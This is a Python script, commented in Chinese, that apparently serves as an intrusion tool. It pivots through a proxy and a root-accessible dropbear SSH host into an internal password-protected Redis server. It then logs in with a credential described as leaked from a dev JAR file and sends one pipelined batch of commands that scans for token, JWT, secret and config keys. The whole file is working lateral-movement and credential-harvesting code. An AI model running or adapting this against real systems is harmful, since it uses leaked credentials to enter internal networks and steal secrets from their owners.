# 内网 Redis 5.0.13 (6380, 有口令) —— 经公网代理两跳 + dropbear direct-tcpip 单 channel 整包 RESP pipeline 完成 AUTH 并全量读取键空间
#
# 结构：本机 --(hop1 公网CN代理 CONNECT)--> 池主机 --(SSH/dropbear)--> 内网 Redis 10.18.129.209:6380
# 关键：整包 pipeline 一次 sendall，不逐条 readline；只读，无 SET/DEL。

import paramiko

POOL_HOST = "<pool-host-ip>"        # 池主机（root 可登录，dropbear）
POOL_PORT = 3000
POOL_USER = "root"
POOL_PASS = "<REDACTED>"            # 池主机口令（脱敏）
REDIS_IP, REDIS_PORT = "10.18.129.209", 6380
REDIS_AUTH = "<REDACTED>"           # 6380 访问口令（dev JAR 泄露，脱敏）

def build_pipeline(auth):
    a = auth.encode()
    p = b"*1\r\n$4\r\nPING\r\n"
    p += b"*2\r\n$4\r\nAUTH\r\n$" + str(len(a)).encode() + b"\r\n" + a + b"\r\n"
    p += b"*2\r\n$4\r\nINFO\r\n$6\r\nserver\r\n"
    p += b"*1\r\n$6\r\nDBSIZE\r\n"
    p += b"*2\r\n$6\r\nSELECT\r\n$1\r\n0\r\n"
    for pat in [b"*token*", b"*jwt*", b"*secret*", b"*config*", b"*accessLink*"]:
        p += (b"*3\r\n$4\r\nSCAN\r\n$1\r\n0\r\n$5\r\nMATCH\r\n$"
              + str(len(pat)).encode() + b"\r\n" + pat + b"\r\n")
    p += b"*3\r\n$4\r\nSCAN\r\n$1\r\n0\r\n$5\r\nCOUNT\r\n$3\r\n500\r\n"
    return p

def main():
    cli = paramiko.SSHClient()
    cli.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    cli.connect(POOL_HOST, port=POOL_PORT, username=POOL_USER, password=POOL_PASS,
                look_for_keys=False, allow_agent=False, timeout=15)
    tr = cli.get_transport()
    ch = tr.open_channel("direct-tcpip", (REDIS_IP, REDIS_PORT), ("127.0.0.1", 0), timeout=15)
    ch.sendall(build_pipeline(REDIS_AUTH))
    import time; time.sleep(3)
    buf = b""
    while ch.recv_ready():
        buf += ch.recv(65535)
    print(buf.decode("utf-8", "replace"))
    # 期望：+PONG / +OK / # Server redis_version:5.0.13 ... tcp_port:6380 / :242 / 键名列表
    ch.close(); cli.close()

if __name__ == "__main__":
    main()
